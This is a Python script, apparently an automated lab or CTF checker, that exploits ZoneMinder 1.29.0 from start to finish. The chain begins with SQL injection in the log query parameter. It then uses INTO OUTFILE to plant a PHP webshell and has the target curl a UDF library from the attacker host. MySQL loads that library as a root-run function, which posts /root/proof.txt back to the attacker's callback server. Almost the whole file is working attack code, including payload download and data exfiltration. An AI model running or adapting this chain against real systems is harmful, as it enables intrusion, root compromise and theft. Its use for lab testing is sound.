#!/usr/bin/env python3
"""Independent network attacker for the authentic Pebbles SQLi -> UDF Root path."""
from __future__ import annotations
import base64
import http.server
import os
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

TARGET = os.environ.get("TARGET_HOST", "pebbles-target")
ATTACKER = os.environ.get("ATTACKER_HOST", "pebbles-attacker")
RESULT_DIR = Path(os.environ.get("RESULT_DIR", "/result"))
UDF_PATH = Path("/attacker/ttp_udf_probe.so")
ROOT_FLAG = None
ROOT_FLAG_EVENT = threading.Event()

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        global ROOT_FLAG
        parsed = urllib.parse.urlparse(self.path)
        if parsed.path == "/ttp_udf_probe.so":
            body = UDF_PATH.read_bytes()
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if parsed.path == "/flag":
            values = urllib.parse.parse_qs(parsed.query).get("flag", [])
            if len(values) != 1 or not values[0].startswith("TTP{"):
                self.send_error(400, "missing flag callback")
                return
            ROOT_FLAG = values[0].strip()
            ROOT_FLAG_EVENT.set()
            self.send_response(204)
            self.end_headers()
            return
        self.send_error(404)
    def log_message(self, fmt, *args):
        # Never log request paths: the /flag callback contains the protected Flag.
        print("[callback] HTTP request handled", flush=True)

def start_callback_server():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", 8000), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server

def reachable(port: int) -> bool:
    try:
        with socket.create_connection((TARGET, port), timeout=4):
            return True
    except OSError:
        return False

def fetch(port: int, path: str = "/", method: str = "GET", data: bytes | None = None):
    request = urllib.request.Request(f"http://{TARGET}:{port}{path}", data=data, method=method)
    if data is not None:
        request.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with urllib.request.urlopen(request, timeout=15) as response:
            return response.status, response.read(262144)
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(262144)

def post_form(port: int, path: str, fields: dict[str, str]):
    return fetch(port, path, "POST", urllib.parse.urlencode(fields).encode())

def inject(sql: str):
    # The genuine ZoneMinder 1.29.0 log query parameter, not a mock route.
    _, body = post_form(3305, "/zm/index.php", {
        "view": "request", "request": "log", "task": "query", "limit": f"100;{sql}#",
    })
    return body

def write_php_webshell():
    marker = "ttp-pebbles-rce-" + str(int(time.time())) + "-" + str(os.getpid())
    php_path = f"/var/www/html/{marker}.php"
    php = "<?php echo shell_exec(base64_decode($_GET[chr(99)])); ?>"
    inject("SELECT '" + php + "' INTO OUTFILE '" + php_path + "'")
    status, body = fetch(3305, "/" + marker + ".php")
    if status != 200:
        raise RuntimeError("ZoneMinder SQLi did not create an executable PHP command channel")
    return marker

def run_as_www_data(webshell: str, command: str) -> str:
    encoded = base64.b64encode(command.encode()).decode()
    query = urllib.parse.urlencode({"c": encoded})
    status, body = fetch(3305, f"/{webshell}.php?{query}")
    if status != 200:
        raise RuntimeError(f"PHP command request failed: HTTP {status}")
    return body.decode("utf-8", "replace")

def main():
    global ROOT_FLAG
    if not UDF_PATH.is_file() or UDF_PATH.stat().st_size < 1000:
        raise SystemExit("CI attacker UDF library is missing or unexpectedly small")
    server = start_callback_server()
    try:
        ports = [port for port in (21, 22, 80, 3305, 8080) if reachable(port)]
        if ports != [21, 22, 80, 3305, 8080]:
            raise RuntimeError(f"unexpected exposed service set: {ports}")

        status, home = fetch(80)
        if status != 200 or b"Pebbles" not in home or b"ZoneMinder" in home:
            raise RuntimeError("normal landing page does not match the reconnaissance path")

        status, default = fetch(3305)
        if status != 200 or b"Apache2 Ubuntu Default Page" not in default:
            raise RuntimeError("port 3305 default Apache page is missing")

        status, tomcat = fetch(8080)
        if status != 200 or b"Tomcat" not in tomcat:
            raise RuntimeError("genuine Tomcat homepage is missing behind Apache on port 8080")

        for port in (80, 3305, 8080):
            status, zm = fetch(port, "/zm/index.php")
            if status != 200 or b"ZoneMinder" not in zm:
                raise RuntimeError(f"unlinked ZoneMinder route is missing from port {port}")

        print("PASS: five exposed services, three distinct HTTP surfaces, ZoneMinder discovery on 80/3305/8080", flush=True)

        webshell = write_php_webshell()
        denied = run_as_www_data(webshell, "id -un; test -r /root/proof.txt && echo ROOT_FLAG_READABLE || echo ROOT_FLAG_DENIED")
        if "www-data" not in denied or "ROOT_FLAG_DENIED" not in denied:
            raise RuntimeError("SQLi-created PHP foothold is not www-data or can read the Root Flag")
        print("PASS: real SQLi -> MySQL INTO OUTFILE -> PHP command execution as www-data", flush=True)

        transfer = (
            f"curl -fsS --max-time 20 http://{ATTACKER}:8000/ttp_udf_probe.so "
            "-o /tmp/ttp_udf_probe.so && chmod 0644 /tmp/ttp_udf_probe.so "
            "&& test -s /tmp/ttp_udf_probe.so && sha256sum /tmp/ttp_udf_probe.so"
        )
        downloaded = run_as_www_data(webshell, transfer)
        if "ttp_udf_probe.so" not in downloaded:
            raise RuntimeError("target did not download UDF from independent attacker HTTP service")
        print("PASS: real UDF library delivered over the attacker-controlled HTTP service", flush=True)

        plugin_file = "ttp-plugin-dir-" + str(os.getpid()) + ".txt"
        inject(f"SELECT @@plugin_dir INTO OUTFILE '/var/www/html/{plugin_file}'")
        status, plugin_body = fetch(3305, "/" + plugin_file)
        if status != 200:
            raise RuntimeError("could not discover MySQL's real plugin_dir through SQL injection")
        plugin_dir = plugin_body.decode().strip()
        if not plugin_dir.startswith("/") or ".." in plugin_dir:
            raise RuntimeError(f"invalid MySQL plugin_dir response: {plugin_dir!r}")
        plugin_path = plugin_dir.rstrip("/") + "/ttp_udf_probe.so"

        table = "ttp_udf_" + str(os.getpid())
        inject(f"CREATE TABLE zm.{table}(payload LONGBLOB)")
        inject(f"INSERT INTO zm.{table} VALUES(LOAD_FILE('/tmp/ttp_udf_probe.so'))")
        inject(f"SELECT payload FROM zm.{table} INTO DUMPFILE '{plugin_path}'")
        inject("CREATE FUNCTION ttp_exec RETURNS INTEGER SONAME 'ttp_udf_probe.so'")
        print("PASS: SQLi LOAD_FILE / DUMPFILE placed library in actual MySQL plugin_dir", flush=True)

        command = (
            f"curl -fsS --max-time 15 --get --data-urlencode flag@/root/proof.txt "
            f"http://{ATTACKER}:8000/flag"
        )
        inject("SELECT ttp_exec('" + command + "')")
        if not ROOT_FLAG_EVENT.wait(20):
            raise RuntimeError("genuine MySQL UDF did not return Root Flag through callback")
        if not ROOT_FLAG or not ROOT_FLAG.startswith("TTP{") or not ROOT_FLAG.endswith("}"):
            raise RuntimeError("callback returned invalid Root Flag")
        RESULT_DIR.mkdir(parents=True, exist_ok=True)
        (RESULT_DIR / "root-flag").write_text(ROOT_FLAG + "\n", encoding="utf-8")
        print("PASS: MySQL UDF executed as container UID 0 and returned exact protected Root Flag", flush=True)
    finally:
        server.shutdown()

if __name__ == "__main__":
    main()
